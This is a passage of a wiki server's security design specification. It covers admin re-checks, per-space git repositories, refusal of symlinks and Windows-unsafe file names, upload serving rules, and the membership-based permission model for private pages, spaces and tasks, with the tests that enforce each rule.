  An admin is asked for twice: as the request comes in (`adminOnly`), and again as its change is made (`ChangeAsAdmin`, and `WhileAdmin` for invite and reset links), after the request's body, which may come slowly, is read.
  The second time the settings file itself is asked too, which may hold a change not yet in effect; who was disabled, removed or demoted meanwhile changes nothing and gets the same 404 (`TestAnAdminNoMoreChangesNothing`), also for a form that is refused or changes nothing, whose answer could tell what there is (`TestAnAdminNoMoreIsToldNothing`), and in place of the admin pages, which ask again as they are shown.
  Who was removed or disabled meanwhile reads nothing more in it, the main space and their own place neither (`accountLost`).
  What was already being sent, a download or a clone, runs to its end (when a clone is judged: Judged before anything is sent, below).
  What a route that needs no login writes (`authExempt`: the login, setup, sign-up, a welcome link, OAuth's open calls) is judged again as it is written (a welcome link still there and its maker still an admin, sign-up still on, an OAuth connection's user still in the settings in effect), so a change made while its form was on the way lets no one in.

### Each space is its own repository

In format 4 each space is a folder at the wiki's top with a git repository of its own (`main/`, `dev/`, `~/alice/home/`; Layout in `docs/spec/deployment.md`).
The wiki's root is no repository: a start refuses a `.git` there, and so does `--init`, since a repository at the root would hold every space's files and give them all one history.
What a space's repository holds is read by that space's readers, and no other repository holds its files, so a history call asks one space's repository, never a root one.

Zonewiki runs git only in a repository it made (A repository per space in `docs/spec/deployment.md`).
`.zone/repos` lists them, each with its first commit where known; a folder opens as a space only where the settings list the space and `.zone/repos` lists its `.git`.
A `.git` nobody listed (one put there by hand, one cloned in, a `.git` inside an imported or unpacked folder) opens no space: no git runs in it, so its hooks, config and attributes are never read, nothing is made over it, and every read and write there fails (`TestAStoreThatCantBeToldIsClosed`).
Only at the place of a space on the list whose own folder is gone, or was never put there (its making cut off), git looks at the `.git` that came there, to tell whether it holds the space's first commit; nothing its config or hooks name runs (`TestFinishTempsForeignAtThePlace`, `TestALostStoreRunsNothingOfAnothersRepository`), and one that lacks the commit opens nothing.
The way to give such a repository to a space is `zonewiki space adopt SOURCE SPACE`, which reads it outside the wiki's folder.
Its writers are the maker of a space's repository (together with the space), the start, `--init`, an import and `zonewiki space adopt`, each listing only a repository it made itself: `--init` lists `main/.git` right after it makes it, under the same settings lock, and refuses a `main/.git` it finds unlisted, even one whose first commit names Zonewiki (anyone can write such a commit), or one that appears while it waits for its answer, so a folder handed to `--init` gives none of its own histories a space, unless it comes with a `.zone/repos` that lists `main`: that list is trusted as the wiki's own state (a stopped `--init`'s), as a `.zone/repos` in any wiki's folder is, and its `main/.git` becomes main's.
The list trusts the folder at a listed key, not the repository in it: an admin who replaces the `.git` of a listed space's folder by hand gives that repository the space's readers, its history read as that space's by whoever may read that space, and has Zonewiki run git in it, so its config (a filter driver, No hook, fsmonitor or signing of a repository's runs, below) reaches those runs.
That is the admin's own doing on the host, who already holds every file, as editing the settings by hand changes who reads what.
A list that is unreadable or malformed refuses the scan and every making of a repository, so a damaged list never opens a repository.

### Zonewiki's own folders are not served

`.zone/` (the session key, the settings file, the semantic cache), `.git/`, `_tasks/` and every other folder starting with `_` or `.` hold no pages.
`SafePath()` refuses slugs in them, so no page route reads or writes there (Routes in `docs/spec/routes.md`).

Uploads are served only from an `_assets/` folder, by name, and the client code only from `public/`:

| Path | The same file's older address | Served to |
|------|-------------------------------|-----------|
| `/uploads/main/<filename>` | `/_assets/<filename>` | Who is in the main space (a public wiki's visitors too) |
| `/uploads/~<user>/<filename>` (`~` as written or `%7E`) | `/spaces/~<user>/_assets/<filename>` | That user |
| `/uploads/~<user>/<name>/<filename>` (a private space's) | `/spaces/~<user>/<name>/_assets/<filename>` | That user |
| `/uploads/<space>/<filename>` | `/spaces/<space>/_assets/<filename>` | The space's members |
| `/uploads/_tasks/<task id>/<filename>` | `/_tasks/files/<task id>/_assets/<filename>` | Whoever sees the task (the file kept in its space's folder) |

Both addresses are read by one parser and asked one question, who sees the place (`serveUpload`); anyone else signed in, or with a right token, gets the 404 of a file that isn't there. Without either the login gate answers first: the login page, or a 401 to a wrong token.

An upload is sent with `Cache-Control: private, no-cache` (`serveUploadFile`): a browser keeps it but asks again each time it shows it, so the server says who sees it each time (a 304 only to them).
Without that, its time (`Last-Modified`) would let the browser show it from its cache to whoever signs in next on it, or to its user after they left the space.

### A page is the file its name says

What a route or tool opens for a page is the file its slug names and no other.
So the place that was judged (`PlaceOf`: whose it is) is the place of the file that is read or written (`SafePath`).

**A symlink is no page.**
A link made on the host, to a file or a folder, inside the wiki or out of it, is left out of every list and of search (`IterPages`, which search, the backlinks and the page lists read).
It opens nothing and nothing writes through it (400).
So a shared name linking to another user's private page, or to a file outside the wiki, shows nothing of it.
The wiki's own folder may be a symlink: Zonewiki follows it once, at start.
A link swapped in for a page's file while it is read is not read either: the git store reads only the file it looked at (`os.SameFile` of the open file and its look, the open not following a link), and looks again when the file changed between the two (`TestGitstoreReadsNoLinkSwappedInBetweenItsLookAndItsOpen`).
Nor is a folder on the way swapped for a link: on Linux the store opens a page's file a folder at a time from the wiki's folder, none of them through a link (`openat` with `O_NOFOLLOW`: `TestGitstoreReadsNoFolderSwappedForALinkOnTheWay`); elsewhere only the file's own look holds.
`SafePath` is `SafeSlug`'s name rules, which ask nothing of the disk, and the store's judgement of the path (`PagePath`): a path whose links can't be followed opens nothing, never the path as asked (`TestSafePathOpensNothingItCantJudge`), and sharing mode hides a page of such a path.
In a wiki of a repository per space, a page of a space the settings list whose repository isn't made yet, or that is closed (A repository per space in `docs/spec/deployment.md`), has no name: the store's error, not "no page", which only who sees the space is told (`NameUnjudged`); a space on no list keeps no name, and a registry that can't judge is a refusal, never a listing (`TestUnmadeStoresPageUnjudged`, `TestAStoreThatCantBeToldIsClosed`, `TestARegistryThatCantTellIsNeverNotThere`).
A route that then reads the page through the store asks `PageNamed` instead: the same name rules and the same judgement, but a store that keeps no page as a file (`storage.ErrNoFile`, the SQLite store) is no refusal of the name; any other refusal of the store keeps the gate shut (`TestOnGitPageNamedAnswersAsSafePath`, `TestOnSQLitePageNamedTakesAPagesName`). The editor asks the store whether the page is there (`PageText`): a new page's empty editor only where the store says it isn't, a read that failed an error, never an empty page whose save would write over the text (`TestOnSQLiteTheEditorOfAPageIsNeverANewOnes`); and a draft left in conflict is kept by the page's name, so on SQLite too, where no page has a file, it is offered on that page's editor to its own user (`TestOnSQLiteTheEditorOffersItsUsersDraftOfThatPage`). The other routes and views by a page's name ask the store too (`PageThere`, `PageText`), never a file: the history, a version and its changes (the page there, its title and current version, not a page deleted; the history names a page with no file by `<slug>.md` all the same), a tick, a page told of, the view's Links to, paste hint, breadcrumb and last change, and the example pages offered or added; where the store couldn't tell, a route answers an error and a view shows less (no link, no hint, no examples offered), never a page gone to act on. The changes not committed of a page with no file are none (404). The Users tab says a user's private pages stay where the store's `Folders` lists their folder: one holding nothing has none (`TestOnBothStoresAPagesHistoryShowsItThere`, `TestOnBothStoresATickIsOnAPageThere`, `TestOnBothStoresAUsersPrivatePagesAreSeen`).
SQLite: page writes. A page's write names it by `PagePathKey` (`go/internal/access/pagepaths.go`): `SafePath`'s file on git, unchanged, and on a store that keeps no page as a file the path its name has in the wiki's root (`WikiRoot`, as the guide checks name what a guide pulls in), "" where `PageNamed` refuses the name; a gate that asks only whether it is a page's name asks `PageNamed`. So on SQLite a page is changed, deleted, set aside, made, restored (a version or a deleted page), a private home made, a link relinked or pointed into its space, by its name; a viewer is told a page is read-only; whether the page is there is the store's answer, an error it gives returned, never "not there", and a new page lands only where the store finds none at the landing (a page made meanwhile is refused as there, never written over). A page a space's guide pulls in is a guide's page there as on git (`GuidePage` by the page's key), so who writes the space but not its guides changes it no more than on git, nor commits a guide's text not yet in a version (`MayCommit` in `go/internal/pages/merge.go`, which the web asks too). A new page is offered in a private space there too (`SharedNewOffer`) (`TestOnSQLiteAGuidesPulledPageIsAGuidePage`, `TestOnSQLiteAPageIsChangedByItsName`, `TestOnSQLiteANewPageIsNotWrittenOverAPageMadeMeanwhile`, `TestOnSQLiteAPageThatCantBeLookedAtIsNoWrite`, `TestOnSQLitePagePathKeyIsInTheWikisRoot`, `TestOnSQLiteANewPageIsOffered`, `TestOnSQLiteAGuidesPullIsItsOwnersToWrite`, `TestOnSQLiteARestoreCommitsThePendingTextFirst`). Notes (made, appended to a page, moved into the wiki), renames, undo of a page's change and import (its home made first) go by the page's key or name the same way, and a move's early guide check (`MovePullsRefused`, before the move's question) asks the pages' keys, so it refuses on SQLite as on git (`TestOnSQLiteANoteIsMadeAppendedAndMoved`, `TestOnSQLiteAPageIsRenamedItsLinksFollowing`, `TestOnSQLiteAPagesChangeIsUndone`, `TestOnSQLiteAnImportLandsWithItsHome`, `TestOnSQLiteAMoveIntoTheGuidesPullsIsRefused`). Spaces' own moves, a watched page's news and the history view's page gates still ask `SafePath`: a later piece.
The store's file rule (`fileOK` in `go/internal/access/pagepaths.go`, its `NameRules.File`) takes what `SafeSlug` takes (a file put in a page's folder by hand) and an upload: a file directly in one of the uploads' folders (`place.UploadFolderGlobs`, each `*` a name a page's folder may have and no `~`), under a name an upload may have (`pagefiles.UploadNamed`: no leading `.`, so no temp file or staged copy); nothing else in a `_` or `.` folder (`TestTheFileRuleTakesUploads`).
It says what the store may name, not who may write there: `~/<user>/<folder>/_assets` is an upload's folder whether `<folder>` is a private space or a page's folder, and the checks above the store decide.
In a wiki of a repository per space no store is reached through a link either: a space's folder is its git store's root, which judges only the way below it, so the pages' router judges the way above it, from the wiki's folder (which may itself be a link) to the space's folder (`garden`; `~`, `~/alice`, `~/alice/home`), by `lstat`, before every call it hands to that store, one opened earlier too (`Router.Store`, `WithWay`: `storeWay`, the walk shared with the maker's `unmadeWay`).
A link or a file at any part fails the call, never as "not there", so a read, a listing (whole), the wiki's size and a landing are refused, a landing of files on disk by their paths too (`landPaths` asks `storeWay` itself), and an end or a removal of a space whose folder is a link deletes nothing of the folder linked to; the link is neither followed nor resolved, and the store stays opened for when it is taken away (`TestRouterWayIsAskedOnACachedStore`, `TestRouterWayRefusedFailsAListingWhole`, `TestStoreWayRefusesALinkedStore`, `TestStoreWayRefusesALandingOfPathsThroughALink`, `TestStoreWayRefusesASizeThroughALink`).
Left open: a link put there between that look and git's own write (the window the store's look below its root has too), and a `.git` that is a link.
The store reads a file through no link: one on the way to it (to a folder, a file or nothing, or a chain of them), there or not, or at its place is an error to Stat, Open and List, never "not there", so a write by its path is refused rather than led into another folder (`TestGitstoreFilesGoThroughNoLink`, `TestGitstoreFilesListNoLinkOnWay`).
A name the store's rules refuse (a first folder `lost+found`, a `.git` part, a name longer than a file's may be) opens nothing either: such a page, made by hand on the disk, is not read, written or shown, and sharing mode hides it.
Content and access read a page's text and list the pages through the store (`Access.PageStore`: `IterPages`, the guides' readings, the folders a grep is told), which holds every name to `SafeSlug`'s rules; so do the web, the MCP tools and news (`Content.PageText`, `PageThere`, `Req.ShownStats`), a page reached through a link being no page to any of them.
A page whose file can't be looked at (a folder in its place, a read that failed) is neither there nor missing: its view, its preview, a private or a space's home (which is then not made anew), Append to page and the tools' `mcpPageSlug` (`write_page` makes no new page over it) answer an error (`TestAHomeThatCantBeLookedAtIsAnError`, `TestAPageThatCantBeLookedAtIsNoMissingPage`); one the asker doesn't see is "No page" to the tools all the same, visibility asked first (`TestAPageNotSeenThatCantBeLookedAtIsNoPage`). A name through a file (`/page/<file>/x`) is no page: not there, with `ENOTDIR` beside it, in either store (`TestGitstoreReadsFailWhereAFileIsNoPage`, the store contract's "a page past a file"; the SQLite store, which keeps rels as keys, looks up the folders on the way, only where no entry is, and a failed lookup is an error, never "nothing in the way"; its `PagePath` answers that `ENOTDIR`, not `ErrNoFile`, so `PageNamed` refuses the name as git's `SafePath` does, `TestASQLitePagePastAFileIsNoName`). A write that needs that folder (a create, a rename or a folder's move to it, a note, an import, a private home), and every write `WritablePage` checks of a page under it (Edit and the tools' edits, `WritePagesOp`, `ChangePageOp`; Append to page; a delete, `DeletePageOp`; a rename's source, `CheckRename`; a copy set aside, `SetAsideOp`; a note, `NotePath`; the example pages, `ExamplePagesOp`), is refused, to who may write there, as "a file is where a folder on its way would be" (content's `pathUnjudged`, which every write asks where `SafePath` gave no file); not as a hidden folder's name, and a private home isn't taken as made (`TestFileInWayIsSaidToEveryWrite`); anyone else is told what a place they can't write tells them (`TestFileInWayIsNotSaidToWhoMayNotWrite`).
A listing of the pages skips an entry it can't read (a page's name on something that is no file, a folder below the top that can't be listed) and lists the rest: the views and the search show them, and the log names what was skipped (a rename that rewrites every page naming a list refuses a folder skipped in a space the name follows into: `PartPages`; a tag's rename one among the places its user sees: `SeenPagesStrict`), each entry once a run (`storage.Skipped`, `TestPageReadsSkipAnEntryTheyCantRead`, `TestPageThereSkipIsLoggedOnce`).
A space whose store can't be listed at all takes no other's pages out of a list: the stores after it are still asked (`Router.fanOut`, `TestRouterListsPastAFailedStore`), and what is shown to a user is completed from the places they see alone, each listed by itself where a part can be left out (`ListedAround`, `Req.listSeen`, `Req.ShownStats`), kept in no cache other requests share;
  who doesn't see that space is told nothing (`TestVisiblePagesPastAStoreThatCantBeListed`, `TestReadingToolsPastAnUnlistedStoreNotSeen`), who does gets an error from list_pages, the search modal's list, a page's backlinks, the editor's page names and Deleted Pages (`TestShownStatsPastAPlaceNotSeen`, `TestPagesOpenPastAnUnlistedSpaceOnSQLiteToo`, `TestOnSQLiteDeletedPagesPastAPlaceNotSeen`), and from the tools no link into it called dead, but that a part couldn't be read (`linkPages`, `TestLinkToolsCallNoLinkIntoAnUnlistedSpaceDead`); nor does a link or a name no store can look up (too long, a loop, another case) tell who doesn't see the space that one is broken, on a page (`MayBeThere`, `TestNoOddLinkTellsAnOutsiderOfABrokenSpaceOnSQLiteToo`) or from a tool (`TestNoOddNameTellsAToolsOutsiderOfABrokenSpaceOnSQLiteToo`).
What is made for every asker at once (the folders with guides, the pages counted on Spaces, the import link) lists each part of the wiki by itself where the whole can't be (`Req.StatsApart`, `Req.PagesApart`, `Access.ByParts`): a part that failed is unknown, never empty (`access.Unlisted`), and only who sees that part, by its place, is told that one couldn't be read (`TestStatsApartLeavesOutTheUnlistedSpaceOnEveryStore`, `TestUnlistedIsToldWhoSeesThePartOnSQLiteToo`); what writes or judges names never asks it. The log names the store and the cause once, again when the cause changes or it answered in between (`oplog.Said`).
A search still answers an error to everyone there: its indexes are shared and take only a whole listing.
What decides on the whole of a place's folder takes a skipped entry as an error: a folder's move moves nothing (`TestPageThereFolderMoveRefusesASkippedEntry`), and a folder the store can't list is never taken for empty where a name is given out (`FolderUse`, `TestFolderUseWhatTheStoreWontList`).
A grep and a tag's rename read only the spaces their asker sees, by one rule: a folder there that can't be listed, at any depth, refuses them (`TestGrepRefusesWhereTheFoldersCantBeListed`, `TestGrepRefusesPastASeenUnreadableFolder`), as fewer pages would read as all; a page there whose text can't be read leaves the grep's other hits and is said beside them (`storage.UnreadPages`); an entry that is no page (a pipe named `x.md`) is logged and passed over, wherever it lies (`storage.OnlyPagesSkipped`, `TestGrepPassesOverAPipe`, `TestSeenPagesPassOverAPipeAndRefuseAnUnlistedFolder`); what can't be read in a space they don't see stops neither.
In the SQLite store the places an asker sees are those the settings name (`seenByName`), so a damaged row of another's is never come to (`TestSQLiteADamagedSpaceTakesNoOthersPages`); where the spaces' files can't be listed it is an error, never only the places that can be told.
Where the wiki is kept in a store per space, a seen store is read whole, as each of its pages is in the one space asked (`TestSeenStoresHoldOnlyPagesFound`).
In the layout before, a grep leaves out the pages at the wiki's top its asker doesn't see, and is refused where those can't all be listed, never run on fewer exclusions.
The folders a grep is told, and there the pages at the top it leaves out, are what the store lists: a file at the top the store lists as no page (a link, a name its rules refuse: none the wiki writes) is not left out, so `git grep` reads it, and its hits are shown only where `VisibleSlugs` lets them (open: B6.5's grep on the store).
Whether a page is there is asked of the store too (`storage.Exists`), and a look that fails (no permission, a link on the way that leads to itself, a folder in the page's place) is never "not there": a create, a restore, a rename onto the name and the commit of what the page holds uncommitted stop with the error before anything is written, also where `SafePath` couldn't judge the path, to whoever may write there (`TestPageThereTakesWhatItCantSayForNoFreeName`); a file where a folder on the way would be is no page (below).
A listing that fails as a whole (the request ended, the wiki's folder can't be read) is an error: nothing kept across requests takes it (the scan of who changed the pages, the search's pages and indexes: `TestLastCommitsTakeNoListingOfAnEndedRequest`, `TestSearchKeepsItsPagesPastAnEndedRequest`), and what shows the pages answers it as an error, never as a wiki without them: the search, the page list (`/api/pages-list`), a page's view (its backlinks, related pages, a note's pages to link from), a list's Backlinks, `list_pages` (`TestAViewWhosePagesCantBeListedFails`, `TestAViewWhoseListingAloneFailsFails`, `TestListPagesSaysThePagesCouldntBeListed`).

**A name the file system would read as another is refused**:

- a `\` (a folder's end on Windows),
- a folder or page name ending in `.` or a space (which Windows drops),
- a `:` in a folder's or page's name (which on Windows names a stream inside another file, and git can't check such a file out there),
- one of Windows' device names as a folder's or page's name: `con`, `prn`, `aux`, `nul`, `com0`–`com9`, `lpt0`–`lpt9`, `conin$`, `conout$`, in any case, alone or before a dot (`nul.old`); a write to one would be lost,
- a short 8.3 name, or a case by which the file system would find another folder (the path it resolves is not the path asked for).

Zonewiki refuses these on every system, not only on Windows (where it doesn't run but in WSL2): a wiki is plain files that are copied, synced and cloned, and a page that one system can't store is no page.
For a `:` and a device's name, which a person may type (a page called "Aux"), the answer says why and to pick another name (`NameRefused`), in the browser and to an assistant; for a `~` outside the users' folder, where a personal space's pages are, of the name alone.

A space's folder is read only as spelled: the names in it are lower-case letters, digits and `-`, so `DEV/x`, `~/Alice/home/x` and `ſhed/x` are no one's (`place.StoreOf`).
A name that differs in case alone from a taken one is taken all the same, as a case-insensitive volume would keep the two in one folder (`SpaceNameTaken`, `FolderLies`).
`spaces` and `private` are no space's folder, so what lies under them at the wiki's top is no one's, and so is `groups/` while no space has that name; `main/private/` and `main/groups/` are main-space folders as any other.
What the history holds in `private/` and `groups/`, from before `spaces/` (in format 4 `main/private/` and `main/groups/`), is read as any main-space path (The history from before spaces/, below).

**An upload likewise** (`UploadPath`, which every door to an upload asks for the file's path in the wiki: the routes that serve and write one, `read_file` and `upload_file`, a page's files taken along when it moves).
Its name is one plain part: no `/`, no `\` (which leads out of the folder on Windows), no dot file, no end in `.` or a space, no device's name (`nul.png`).
A `:` an upload may have: screenshots are named by the time, and no system Zonewiki runs on minds it.
A closed space, or one whose file can't be read, has no upload: every name is answered as one no file has, to its members and owners too (`TasksClosed`; A space closed in `spaces.md`).
Its file is the one the name says, so an upload reached through a symlink (the file, or the `_assets/` folder) is none: no door serves it, reads it or writes through it.
Every door reads an upload through the store (`OpenUpload`, `StatUpload`: `Files.Open` and `Stat`), which judges the way to it a part at a time and opens it through no link, so a link swapped in after the name was judged is not followed either;
every writer lands the file as a write of its own (an upload, an import's file, a move's copy, an undo's), whose rel the store judges the same way.
What the store can't look at (an unreadable folder, a link on the way) is an error, never "not there": a route answers 404 and logs it, `read_file` answers the error, a move is refused, and nothing is written there.

## The permission model

### Private pages and tasks

Another user's private pages and tasks (`~/<user>/`, tasks in `~/<user>/home/_tasks/`, `docs/spec/users.md`) are left out of every list, count and search.
Opened directly they are 404, also when they don't exist (`refusePage`; an unknown task id likewise), so nothing tells what is in someone's folder.

The rules are in `go/internal/access/access.go` alone (`CanSee`, `CanWrite`, `CanSeePath`, `CanSeeTask`; `CanSeeInHistory` for what reads the past alone).
Each asks the place of what is asked for (`Place`: the main space's (`main/`), the wiki's guide, a user's, a made space's (`<name>/`, a group's folder among them), a task's files, no one's): who sees what is kept there (`Sees`), and who writes there (`Writes`).
Who sees a place is who is in it, and that is one question, `Member(place, asker)`, asked of the place's member list (`Members`).
The main space's list is its file's, `.zone/spaces/main` (The main space's member list in `docs/spec/users.md`), and with no file, or one that can't be read, it is empty, never everyone's; a wiki not named yet lets no one in before its naming, whatever a file a failed naming left behind says.
The wiki's guide's is fixed: every user reads, admins write; a user's that user, who owns it; a made space's is its file's, `.zone/spaces/<name>` (A space's member list in `docs/spec/users.md`), and with no file, or one that can't be read, it is empty; no one's is empty, so no one is in it.
An entry of a list is everyone, a user, a group or the admins, each with a role, and the asker is in the place when an entry takes them in: the main space's everyone any asker (a visitor, and Zonewiki itself, which has no name), a made space's every user who has an account (never a visitor), a user the asker of that name, a group who is in it (`MemberOf`, by way of the groups it is made of too, and not disabled), the admins whoever has the admin role; in the main space and a made space no one whose account is disabled or waits for approval, whatever names them.
The wiki's guide takes in a visitor and Zonewiki itself where the main space does, to read alone (`AsReader`).
An entry of the role reads takes its people in to read alone (`AsReader`): they see what a member sees and write nothing there, unless another entry takes them in to write, as the highest role wins.
An entry that can't be read takes in no one; an entry that names no user and no group counts for no one.

#### Entries that name no one

A list names users and groups by their names, and a name that comes to be must not inherit an entry left naming it.
So every change of the settings file Zonewiki writes (`saveConfig`: the browser's doors, sign-up, an approval, the commands) carries what it does to a name into every space's list, under the settings file's lock: a user or group it makes, or a user it approves, has every entry already naming it taken out before the file is written, in a space's file that can't be read too, and the file isn't written if that can't be done; a user removed or a group ended has its entries taken out after the write, and a group renamed has them carried to its new name, only those that are read: one that isn't but names the name is taken out, never carried into one that is (Entries that name no one in `docs/spec/users.md`).
After the write a step that stops leaves an entry naming no one, which counts for no one and is taken out before that name is made again.
A settings file edited by hand and reloaded writes no list, so a user or group it makes takes over an entry left naming it: what a hand edit of the file says is the host's.
No new group may be called `private`, `main`, `everyone` or `admins`, nor a new user `everyone` or `admins`, as a list reads those as words (User names and The names no group has in `docs/spec/users.md`).
A task's files have no list of their own: who sees the task is in the place of its files (`SeesTaskFiles`), as they are in the task's place (`listedAs`), so nobody reads or writes the files of a closed space's tasks; by a path, a task's file in a space's folder is seen by who sees the task where the task is kept now, no one's in any other folder, and in the history by who is in the space of that folder, whether or not they see the task, every version alike: under the main space's `_tasks/files/` by its members, never by a visitor (`seesTaskFilesAt`, `seesTaskFilesPast`).
Its answer says as what (`membership`: `NotIn`, `AsReader` (the wiki's guide), `AsMember` or `AsOwner`, the highest role of the entries that take the asker in), and a door asks through `Sees`, `Own` or `Theirs`, which ask it; an owner writes the space's guides (`writesGuide`), manages every list in it and deletes anyone's task or comment there for good (`OwnsTasksAt`), and manages the space itself, its member list, title and end (`ManagesSpace`; Managing a space in `docs/spec/spaces.md`).
What lists, searches or reads the history asks `Finds`: who sees the place, and for the wiki's guide who is in the main space too, as the guide lies in its folder.
A made space's list is a lookup: the settings in effect carry each space's entries by a user's name and by a group (`spaceBook`, made when a file changes), so who is in it costs a lookup for the asker's name and one for each of their groups, and the spaces an asker is in (`SpacePlaces`) are found by the lookups of which spaces name them, their groups, everyone or admins: no request walks the users, the groups or the spaces to say who sees a page.
What a connection was given less than its user sees (Who asks is an asker, below) is applied in that function, to the place before its list is read, and decides in no other.
On it are built the made spaces an asker is in (`SpacePlaces`; `SpacesFor` for their names, where a name is shown), whether their own private place is there for them (`HasPrivate`, `LacksPrivate`), which owners' task files the store reads for them (its hooks `HasPrivate`, `TaskSpaces` and `TaskPrivateSpaces`, the last two under the settings the request runs under), and a place's people (`PlaceSeers`: the users who can sign in and are in it, each asked as themselves; `losers`, `ListMembers`).
A place's people, a group's people and the users who can sign in are worked out once for each set of settings and kept on them (`settingsPeople`, in `go/internal/access/membership.go`), each place's the first time it is asked: the settings are never changed once made, and a reload, a change of a space's file, a user disabled or a group's people changed are new settings, with nothing worked out yet, so what is kept can't answer for data it wasn't made of.
Nothing of it is on disk, and a member list that can't be read takes in no one there too.
Who is in a group is another question: the settings' fact about people, asked by a name (`MemberOf`, `GroupsOf`, `GroupMembers` in `go/internal/people/users.go`), which knows no connection.
A user whose connection was given less is still a member of their groups, and is told, mailed and given tasks as one; that fact is never asked to decide which page, task or list an asker sees.
The Groups page (`go/internal/web/groupsweb.go`) shows its own parts by it (a group's people, and the spaces naming the group that the person is in, each asked of the space's list), to the person signed in by a session; no connection's token reaches it.
Whether every reader of one place sees another (`Within`) is a third: it goes by how groups are made (`groupIn`), not by who is in them now, and a user's place is within a made space while its list takes that user in by name, by a group they are in, as an admin or as a user.
It is asked of the two member lists, whatever their roles: every entry of the one is covered by an entry of the other.
The main space's everyone covers every entry; a made space's everyone every entry but the main space's everyone, which also takes in visitors and Zonewiki itself, so a main space with everyone is within no made space; the admins themselves and a user while that user is an admin; a group itself, the groups it is made of and a user while that user is in it; a user only themselves.
Every place, no one's and a task's files too, is within a main space whose list has everyone; short of that, no one's and a space whose list is empty (an empty list) and a task's files (no list) are within no place, and no place is within them, but that the main space and a made space are each within themselves.
A place nobody named is no one's: `Place`'s zero value (`Place{}`, a variable or a field left unset, a key a map doesn't have) is seen by no one, is not shared and keeps no uploads, so code that forgets to say whose something is shows it to nobody.
What is everyone's says so, with `Everyone()` (`TestAPlaceNobodyNamedIsNoOnes`).
In the server's Go code a place's kind and its name (`Place.Kind`, `Place.Name`, `OfUser` …) are read in three files of the access code alone: `go/internal/access/place.go` with package place, `go/internal/place` (what a place is), `go/internal/access/membership.go` (who is in one) and `go/internal/access/placewords.go` (how a place is said and shown); `go/internal/access/access.go`, which decides who may see and change what, asks the place as any other code does (the templates and the browser's code draw the marks themselves).
Code elsewhere asks the place what it wants to know: whether it is everyone's, one user's or a group's members' (`Place.Shared`, `Place.Personal`, `Place.ForMembers`), who sees it (`Sees`, `Own`, `Theirs`, `Within`),
where it keeps its pages, its home page, its uploads and its search index (`Place.Folder`, `Home`, `Uploads`; `Place.IndexName`),
who made a change found there unseen, whose lists a page there names, and which of the tasks a page names every reader of it sees (`Place.Author`, `Place.ListsOwner`, `EveryReaderAsk`).
It says a place in words or marks with a function of `go/internal/access/placewords.go` (`PlaceWho`, `PageSeenBy`, `WhoOpens`, `PlaceName`, `PlaceSign`, `SignedText`, `PlaceMark`, `GroupTitle`, `LinkMark`, `FolderLabel`, `PlaceCrumb`, `HomeText`, `NewFrom` for a link to a new page),
and hands it to the templates and the browser's code, which draw the marks themselves, as `MarkedAs` tells it.
What says whose a place is under a name of its own (`Place.Author`, `Place.ListsOwner`, `Place.IndexName`, `MarkedAs`, `PlaceName`, `NewFrom`) is listed wherever it is used outside the access code, so a use that reads the kind back from one is looked at.
A place comes from `PlaceOf(path)`, `PlaceAt(folder)` (a user's or a group's folder exactly as a route or a link spells it), `OwnerPlace(owner)`, `PlaceOfTask(id)` or `Everyone()`; outside the access code no `Place` is written out with its fields, or converted from a value of its fields' type (`TestAPlacesKindIsNamedInOnePlace`, `TestWhatAPlaceAnswers`).
What is told apart without a place is not held to this: a path's first folders (`InSpaceFolder`, where a refusal chooses its words for a group's folder or a user's), a task's or a list's owner (`Owner.Group`, `Owner.Personal`, `Task.Private`, `ListInfo.Private`, `ListInfo.Group`), and a link's `?from=` read back (`group:<name>`).
A task's or a list's owner is a type, `taskmodel.Owner` (`go/internal/taskmodel/owner.go`), which alone knows how an owner is written: outside that file an owner is made by its constructors and asked by its methods, never compared with a string or taken apart (the compiler, as its text is unexported, and `TestAnOwnerIsAskedNotSpelled` for its `String()`), and the place it is in is `OwnerPlace(owner)`'s to say.
Where a place is kept is said in `go/internal/access/place.go` and package place (`go/internal/place`): in the server's Go code no place's folder (`~/<user>/home`, `<group>`) is put together outside them, and a path into one starts from the folder it gives; the templates' texts and the browser's code spell the names themselves.
Code elsewhere asks for a place's folder (`Layout().Folder(p)`, `PrivateFolder`, `UserFolder(name)`, `SpaceFolder(name)`, which are folders, not places: whose a path is stays `PlaceOf`'s), asks whether a path is in a user's or a group's folder (`InUserFolder`, `InSpaceFolder`), and asks for the name of the folder of them all where it lists it whole or names it in a message (`SpacesFolder()`);
the task store is told where an owner's files are (`OwnerFolder`, `FolderOwner`), and a pattern that spells such a path (an upload's link, a note's name, a commit message's path) is defined in `go/internal/access/place.go` (`TestTheKeptFoldersAreBuiltInOnePlace`); what `go/internal/access/place.go` says doesn't depend on who asks, so nothing in it takes an asker (`TestAPlaceIsWhatItIsWhoeverAsks`).
The routes are spelled where they are registered (`/private`, `/groups/{group}`, `/spaces/{space}/_assets/{file}`), and so are the templates' links to them.
`tests/test_places.py` probes every route and MCP tool for leaks, of a user's private place, (the probes that have to do with pages and files) of a group's folder and a made space, and of the main space narrowed and off, and fails for a new one that isn't probed.
Private is hidden inside Zonewiki, not encrypted: the files, the git history and a git remote hold everything.

### A typed name is judged for its asker

A name someone types (a page to read, write, rename into, relink from, name in a page field, a folder to move or import into, a home, a note, a watch, a space's target of Move to space…) is judged by `NameFor(asker, name)` in `go/internal/access/pagepaths.go`, in this order: whether it is a safe name at all (`SafeSlug`), whether the asker sees its place (`CanSee`), and only then whether the store keeps a page by that name (`PageNamed`); a folder is asked as `<folder>/page`.
Its answer is `NameRefused`, `NameUnseen`, `NameUnkept`, `NameUnjudged` or `NameKept`, and a door goes on only on `NameKept`.
`NameUnjudged` is given only to who sees the place, where the store couldn't be asked (a space's folder that can't be looked into, a store not opened): the door stays closed, but says that a part of the wiki couldn't be read, or that nothing was changed, never that the name is wrong or the page not there; a store's own no (a link or a file on the way) stays `NameUnkept` (`TestANameInASpaceThatCantBeReadIsUnjudgedToWhoSeesIt`).
So the store isn't asked about a name in a place the asker doesn't see: whether that place is made, merely listed, or not there at all gives the same answer, word for word, and leaves no folder behind on disk (`TestAWriteToAnUnseenPlaceIsRefusedAlike`, `TestWatchKeyOfAnUnseenPlaceIsNone`, `TestWatchesFolderOfAnUnseenPlaceIsNone`, `TestARelinkToAnUnseenPlaceIsRefusedAlike`, `TestAPageFieldOfAnUnseenPlaceIsTheNameAlone`; the store's test hook `Routed` fails a test that asks it).
A write into a folder in no space of the asker's says "that folder is in no space of yours", one sentence for a group's, another user's and a space not made.
